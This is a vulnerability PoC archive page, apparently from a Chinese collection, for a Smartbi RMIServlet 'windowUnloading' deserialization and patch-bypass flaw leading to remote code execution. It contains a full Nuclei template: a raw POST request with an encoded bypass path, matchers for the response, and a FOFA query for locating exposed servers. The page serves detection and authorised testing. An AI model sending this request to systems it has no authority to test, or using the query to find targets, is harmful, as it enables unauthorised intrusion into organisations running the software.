---
title: 'smartbi-deserialization: Smartbi windowunloading Interface - Deserialization'
cve: ''
severity: 高危
type: ''
vendor: smartbi
product: smartbi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/smartbi/smartbi-deserialization.yaml
biupoc_url: https://poc.biu.life/ti/oDALGFzqNVb9SJjpTFY_5bseiLtv1EKaRY5LScRohxwLX_usnxz6tdtJf3Q1kfM44Vlm5ncf1X5_SmGyRlBtcY1KhAeeZaX_VtZ55yJ3Y74fiZ0m
references:
- https://s4e.io/tools/smartbi-deserialization-of-untrusted-data
- https://y4tacker.github.io/2023/08/23/year/2023/8/%E6%B5%85%E6%9E%90Smartbi%E9%80%BB%E8%BE%91%E6%BC%8F%E6%B4%9E-2/
- https://www.ch35tnut.com/zh-cn/vulnerability/smartbi-rce/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Smartbi-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://rivers.chaitin.cn/blog/cqgutip0lne7jdu9ufi0
- https://cn-sec.com/archives/1854622.html
- https://www.aqtd.com/nd.jsp?id=4798
- https://zhuanlan.zhihu.com/p/652865757
- https://qkl.seebug.org/vuldb/ssvid-99716
- https://github.com/UltimateSec/ultimaste-nuclei-templates/blob/main/smartbi/smartbi-windowunloading-deserialization.yaml
- https://stack.chaitin.com/vuldb/detail/e582e1f7-0bc2-4e27-bf8d-b0dc29b70d45
- https://cn-sec.com/archives/2982723.html
---

# smartbi-deserialization: Smartbi windowunloading Interface - Deserialization

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oDALGFzqNVb9SJjpTFY_5bseiLtv1EKaRY5LScRohxwLX_usnxz6tdtJf3Q1kfM44Vlm5ncf1X5_SmGyRlBtcY1KhAeeZaX_VtZ55yJ3Y74fiZ0m) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：smartbi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Smartbi big data analysis platform has a remote command execution vulnerability. An unauthenticated remote attacker can use the stub interface to construct a request to bypass patch restrictions and then control the JDBC URL, which can ultimately lead to remote code execution or information leakage.

## PoC

```yaml
id: smartbi-deserialization

info:
  name: Smartbi windowunloading Interface - Deserialization
  author: SleepingBag945
  severity: high
  description: |
    The Smartbi big data analysis platform has a remote command execution vulnerability. An unauthenticated remote attacker can use the stub interface to construct a request to bypass patch restrictions and then control the JDBC URL, which can ultimately lead to remote code execution or information leakage.
  reference:
    - https://stack.chaitin.com/techblog/detail?id=122
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/smartbi-windowunloading-other.yaml
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Smartbi%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-94,CWE-502
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="SMARTBI"
  tags: smartbi,deserialization,vuln

http:
  - raw:
      - |
        POST {{path}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        className=UserService&methodName=isLogged&params=[]

    payloads:
      path:
        - /smartbi/vision/RMIServlet?windowUnloading=&%7a%44%70%34%57%70%34%67%52%69%70%2b%69%49%70%69%47%5a%70%34%44%52%77%36%2b%2f%4a%56%2f%75%75%75%37%75%4e%66%37%4e%66%4e%31%2f%75%37%31%27%2f%4e%4f%4a%4d%2f%4e%4f%4a%4e%2f%75%75%2f%4a%54
        - /vision/RMIServlet?windowUnloading=&%7a%44%70%34%57%70%34%67%52%69%70%2b%69%49%70%69%47%5a%70%34%44%52%77%36%2b%2f%4a%56%2f%75%75%75%37%75%4e%66%37%4e%66%4e%31%2f%75%37%31%27%2f%4e%4f%4a%4d%2f%4e%4f%4a%4e%2f%75%75%2f%4a%54

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"H~CxOm~"'

      - type: word
        part: header
        words:
          - 'text/plain'

      - type: status
        status:
          - 200
# digest: 490a0046304402203579cc104ab2cd6514dcfd44f3f42cc57a5d4ece2745a7c4898688eb288c52a9022002c3d701ce079d9a5ae45049377d142eff1b5ec9d816f70fa35ead744b92f367:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_smartbi-deserialization-smartbi-windowunloading-interface-deserialization.yaml`](../../pocs/2025/2025_smartbi-deserialization-smartbi-windowunloading-interface-deserialization.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/smartbi/smartbi-deserialization.yaml
- https://s4e.io/tools/smartbi-deserialization-of-untrusted-data
- https://y4tacker.github.io/2023/08/23/year/2023/8/%E6%B5%85%E6%9E%90Smartbi%E9%80%BB%E8%BE%91%E6%BC%8F%E6%B4%9E-2/
- https://www.ch35tnut.com/zh-cn/vulnerability/smartbi-rce/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Smartbi-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://rivers.chaitin.cn/blog/cqgutip0lne7jdu9ufi0
- https://cn-sec.com/archives/1854622.html
- https://www.aqtd.com/nd.jsp?id=4798
- https://zhuanlan.zhihu.com/p/652865757
- https://qkl.seebug.org/vuldb/ssvid-99716
- https://github.com/UltimateSec/ultimaste-nuclei-templates/blob/main/smartbi/smartbi-windowunloading-deserialization.yaml
- https://stack.chaitin.com/vuldb/detail/e582e1f7-0bc2-4e27-bf8d-b0dc29b70d45
- https://cn-sec.com/archives/2982723.html
